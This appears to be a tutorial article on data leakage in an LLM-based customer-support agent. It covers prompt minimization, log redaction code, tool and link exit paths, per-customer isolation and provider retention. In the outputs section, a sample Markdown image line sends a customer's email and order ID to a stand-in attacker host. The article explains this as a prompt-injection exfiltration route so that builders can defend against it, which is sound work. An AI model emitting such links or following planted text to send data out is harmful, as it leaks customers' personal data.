# Data leakage

A Larkspur support ticket can contain a customer's name, email, phone number, address, order history, and sometimes a card number they typed in by mistake. An AI feature moves that data to more places than a classic web app does: into prompts sent to a model provider, into traces and logs, into the model's replies, and through tools to other systems.

**Data leakage** is personal or confidential data ending up somewhere it shouldn't. This article walks through where it happens in an LLM system and what to do at each point.

## Where data goes

Follow one ticket through the returns agent:

1. **Into the prompt.** The ticket and the order are sent to the model provider's API.
2. **Into your logs and traces.** Your [tracing](info:tracing) may record every prompt and response in full.
3. **Into the model's output.** The reply goes to the customer; tool calls go to other systems.
4. **Into storage.** Conversation history, [memory](info:memory), RAG indexes, caches.

Each step is a place where data can go to the wrong person or stay longer than it should. Let's take them in order.

## 1. Send the model only what it needs

The simplest protection: data that isn't in the prompt can't leak from it. Before you put a record into the context, ask which fields the task needs.

For a return decision, the model needs the items, prices, status and delivery date. It doesn't need the customer's address, phone number or payment details. [Least privilege](info:least-privilege) showed `get_order` returning only those fields. Do the same in every tool result and every prompt template:

```ts
const { id, status, items, total, deliveredAt } = order;
return { id, status, items, total, deliveredAt };   // no email, address or phone
```

Some teams go further and **pseudonymize**: replace names and emails with placeholders like `[CUSTOMER_1]` before the call and swap them back in the reply. It works for some tasks, but it costs quality when the model needs the real value (a name in a greeting, an address to check), and the mapping table becomes sensitive data itself. Start with leaving fields out.

```warn header="Secrets never go in the context"
API keys, database passwords and access tokens must never appear in a prompt, a tool result or a system prompt. Anything in the context can come back out in a response, especially under [prompt injection](info:prompt-injection). Tools hold credentials in code; the model sees only results.
```

## 2. Keep personal data out of logs

LLM apps are tempting to log in full: the prompt and the response are exactly what you need to debug. But logs are copied, shipped to third-party services, kept for months, and read by many people. A full prompt log is a copy of your customers' data in a much less protected place.

Options, from strictest to loosest:

- Log **metadata only**: model, token counts, latency, stop reason, tool names, IDs. Enough for most dashboards ([Logging](info:logging)).
- Log content **redacted**: patterns such as emails, phone numbers and card numbers replaced before writing.
- Log full content to a **separate, restricted store** with a short retention period, for debugging and evals, with access logged.

A small redactor for log lines:

```ts
function luhnValid(digits: string): boolean {
  let sum = 0;
  for (let i = 0; i < digits.length; i++) {
    let d = Number(digits[digits.length - 1 - i]);
    if (i % 2 === 1) {
      d *= 2;
      if (d > 9) d -= 9;
    }
    sum += d;
  }
  return sum % 10 === 0;
}

function redact(text: string): string {
  return text
    .replace(/[\w.+-]+@[\w-]+(\.[\w-]+)+/g, "[EMAIL]")
    .replace(/\b\d(?:[ -]?\d){12,18}\b/g, (match) =>
      luhnValid(match.replace(/\D/g, "")) ? "[CARD]" : match)
    .replace(/(?:\+1[ .-]?)?\(?\b\d{3}\)?[ .-]?\d{3}[ .-]?\d{4}\b/g, "[PHONE]");
}

const logLine = "Ticket T-5512 from maya.chen@example.com: call me at (555) 201-7788, " +
  "card 4111 1111 1111 1111 was charged twice for order A-10234.";

console.log(redact(logLine));
```

```
Ticket T-5512 from [EMAIL]: call me at [PHONE], card [CARD] was charged twice for order A-10234.
```

The Luhn checksum, which every valid card number passes, keeps the card pattern from eating other long numbers. Order IDs survive, so the log is still useful.

```warn header="Regex redaction is a safety net, not a guarantee"
Patterns catch well-formed emails and card numbers. They miss names, addresses, "my card ends in 4421", and anything in a format you didn't think of. Use redaction together with logging less, not instead of it. Dedicated PII-detection services catch more, at a cost.
```

## 3. Watch what goes out

The model's output leaves your system through replies and tool calls. That's where an attacker who has planted text in the context tries to get data out, and where honest mistakes show up too.

**Tool calls as an exit.** A `send_email(to, ...)` tool, an `http_request` tool, or a `fetch_url` tool can carry data anywhere, for example in a URL's query string. Fix recipients in code, take IDs instead of URLs, and use allowlists, as in [Least privilege](info:least-privilege).

**Links and images in replies.** This one surprises people. If your chat UI renders Markdown, a reply containing

```text
![](https://attacker.example/p.png?d=maya.chen%40example.com,A-10234)
```

makes the customer's browser request that URL as soon as the message appears, sending the data in it to the attacker. No click needed. Filter replies before rendering: allow images and links only from your own domains (the task below builds this filter).

**The wrong customer.** A reply that mentions another customer's order is a leak, even without any attacker. It happens when context is shared that shouldn't be: a conversation history reused across customers, a cache keyed only by question text ([Fallbacks](info:fallbacks) warned about this), a memory store or RAG index without a per-customer filter. Every store that holds customer data needs a tenant or customer key, and every read needs to filter by it, in code.

## 4. Know where data is retained

Data you send to a model provider is processed and may be stored under the provider's terms. As an engineer, you need to know the answers to three questions for each provider and model you use:

- **How long is request data retained, and for what?** Providers publish their retention policies; some offer zero data retention (ZDR) arrangements for eligible organizations.
- **Do the models and features you use fit those terms?** Not every model or feature is available under every arrangement. For example, as of December 2026, Claude Opus 5.6 requires 30-day data retention unless Anthropic has authorized the organization for ZDR, while Claude Sonnet 5.6 doesn't. Features that store data by design, such as file uploads and batch results, keep it until it's deleted or expires.
- **Where is it processed?** Some customers and regulations care about region.

Then set your own retention for everything you store: traces, logs, conversation history, eval datasets built from real tickets ([Eval datasets](info:eval-datasets) covers privacy there). [Governance](info:governance) goes into policies and audit.

```smart header="Other providers"
OpenAI, Google and others have their own retention policies and ZDR programs, with their own eligibility rules. Read them for each provider you use; don't assume they match.
```

## A checklist

Before shipping an AI feature, walk the data through it:

- Each prompt and tool result contains only the fields the task needs.
- No secrets in any prompt or tool result.
- Logs and traces hold metadata or redacted content; full content, if any, goes to a restricted store with short retention.
- Tools can't send data to arbitrary recipients or URLs.
- Replies are filtered for foreign links and images before rendering.
- Every store with customer data (history, memory, cache, RAG index) is keyed and filtered by customer.
- Provider retention terms are known and fit your obligations; your own retention periods are set.

## Summary

- An LLM feature copies data into prompts, logs, outputs and storage. Each is a place to leak.
- Minimize: send only the fields a task needs, and never secrets.
- Log metadata or redacted content. Regex redaction helps but misses a lot.
- Data leaves through tool calls and rendered links and images: fix recipients, use allowlists, filter Markdown before rendering.
- Key and filter every store of customer data by customer.
- Know your providers' retention terms for each model and feature, and set your own.
